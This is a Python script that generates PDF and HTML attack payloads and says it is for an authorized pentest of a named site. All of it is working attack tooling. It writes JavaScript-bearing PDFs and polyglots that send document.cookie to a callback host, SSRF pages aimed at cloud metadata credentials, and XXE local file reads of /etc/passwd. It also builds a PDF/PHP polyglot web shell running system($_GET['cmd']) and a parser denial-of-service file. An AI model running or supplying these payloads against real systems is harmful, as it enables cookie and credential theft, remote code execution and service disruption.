#!/usr/bin/env python3
"""
gen_pdf_payloads.py - generate a suite of PDF/HTML test payloads for AUTHORIZED
web pentesting (PDF upload / HTML->PDF conversion / PDF viewer features).

Authorized target for this engagement: hrvn.asia
Do not use against systems you are not permitted to test.
"""
import argparse, os, textwrap

def w(path, data):
    with open(path, "w") as f:
        f.write(data)
    print("[+] wrote", path)

# --- minimal raw-PDF builders (no external deps) ---------------------------

def pdf_with_js(js):
    """Minimal single-page PDF that runs JS via /OpenAction."""
    objs = []
    objs.append("<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R >>")
    objs.append("<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    objs.append("<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>")
    objs.append("<< /Length 44 >>\nstream\nBT /F1 12 Tf 72 720 Td (payload) Tj ET\nendstream")
    objs.append("<< /Type /Action /S /JavaScript /JS (%s) >>" % js)
    body = "%PDF-1.7\n"
    offsets = []
    for i, o in enumerate(objs, start=1):
        offsets.append(len(body))
        body += "%d 0 obj\n%s\nendobj\n" % (i, o)
    xref_pos = len(body)
    body += "xref\n0 %d\n0000000000 65535 f \n" % (len(objs) + 1)
    for off in offsets:
        body += "%010d 00000 n \n" % off
    body += "trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF" % (len(objs) + 1, xref_pos)
    return body

def pdf_metadata_xss(payload):
    return pdf_with_js("/* noop */").replace(
        "/Root 1 0 R",
        "/Root 1 0 R /Info << /Title (%s) /Author (%s) >>" % (payload, payload)
    )

def pdf_annotation_js(js):
    objs = []
    objs.append("<< /Type /Catalog /Pages 2 0 R >>")
    objs.append("<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    objs.append("<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Annots [4 0 R] >>")
    objs.append("<< /Type /Annot /Subtype /Link /Rect [0 0 612 792] /A << /S /JavaScript /JS (%s) >> >>" % js)
    body = "%PDF-1.7\n"; offsets = []
    for i, o in enumerate(objs, start=1):
        offsets.append(len(body)); body += "%d 0 obj\n%s\nendobj\n" % (i, o)
    xref_pos = len(body)
    body += "xref\n0 %d\n0000000000 65535 f \n" % (len(objs) + 1)
    for off in offsets: body += "%010d 00000 n \n" % off
    body += "trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF" % (len(objs) + 1, xref_pos)
    return body

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", default="./pdf_payloads")
    ap.add_argument("--collab", default="http://oob.example",
                    help="out-of-band callback host (Burp Collaborator/interactsh)")
    args = ap.parse_args()
    os.makedirs(args.out, exist_ok=True)
    c = args.collab.rstrip("/")
    o = lambda n: os.path.join(args.out, n)

    # 1. XSS / JS exec via OpenAction
    w(o("xss_openaction.pdf"),
      pdf_with_js("app.alert('XSS-OPENACTION'); try{app.launchURL('%s/openaction',true);}catch(e){}" % c))

    # 2. JS in annotation
    w(o("xss_annotation.pdf"),
      pdf_annotation_js("try{app.launchURL('%s/annotation',true);}catch(e){}app.alert('XSS-ANNOT')" % c))

    # 3. Metadata XSS (echoed into HTML unescaped)
    w(o("xss_metadata.pdf"),
      pdf_metadata_xss("<script>new Image().src='%s/metadata?c='+document.cookie</script>" % c))

    # 4. Generic /OpenAction JS callback
    w(o("js_exec.pdf"),
      pdf_with_js("try{app.launchURL('%s/jsexec',true);}catch(e){} this.getURL('%s/geturl');" % (c, c)))

    # 5. HTML->PDF SSRF (wkhtmltopdf / dompdf / weasyprint)
    w(o("ssrf_htmlpdf.html"), textwrap.dedent("""\
        <html><body>
        <h1>ssrf test</h1>
        <iframe src="%s/ssrf-iframe"></iframe>
        <img src="%s/ssrf-img">
        <img src="http://169.254.169.254/latest/meta-data/">
        <img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">
        <link rel="stylesheet" href="%s/ssrf-css">
        <script>fetch('%s/ssrf-fetch')</script>
        </body></html>""" % (c, c, c, c)))

    # 6. HTML->PDF XXE / local file read
    w(o("xxe_htmlpdf.html"),
      '<?xml version="1.0"?>\n'
      '<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">'
      '<!ENTITY oob SYSTEM "%s/xxe">]>\n'
      '<html><body>'
      '<iframe src="file:///etc/passwd"></iframe>'
      '<iframe src="file:///etc/hosts"></iframe>'
      '<img src="file:///etc/passwd">'
      '<p>&xxe;</p><p>&oob;</p>'
      '</body></html>' % c)

    # 7. Polyglot: valid PDF header + HTML body (upload filter bypass -> stored XSS)
    poly = pdf_with_js("/* */")
    poly_html = poly + ("\n<!-- polyglot -->\n<html><body>"
                        "<script>new Image().src='%s/polyglot-html?c='+document.cookie</script>"
                        "POLYGLOT-PDF-HTML</body></html>" % c)
    w(o("polyglot_pdf_html.pdf"), poly_html)

    # 8. Polyglot: valid PDF header + PHP (upload filter bypass -> RCE indicator)
    poly_php = "%PDF-1.7\n<?php echo 'POLYGLOT-PHP-EXEC:'.@system($_GET['cmd']); ?>\n" + poly
    w(o("polyglot_pdf_php.pdf.php"), poly_php)

    # 9. Malformed / oversized PDF for parser DoS
    malformed = "%PDF-1.7\n" + "<< /Length 999999999 >>\nstream\n" + ("A" * 200000) + "\n"
    malformed += "1 0 obj\n<< /Type /Catalog /Pages 1 0 R >>\nendobj\n"  # self-referential loop
    w(o("malformed_dos.pdf"), malformed)

    print("\n[done] payloads in %s  (collab=%s)" % (args.out, c))
    print("Reminder: authorized target = hrvn.asia only.")

if __name__ == "__main__":
    main()
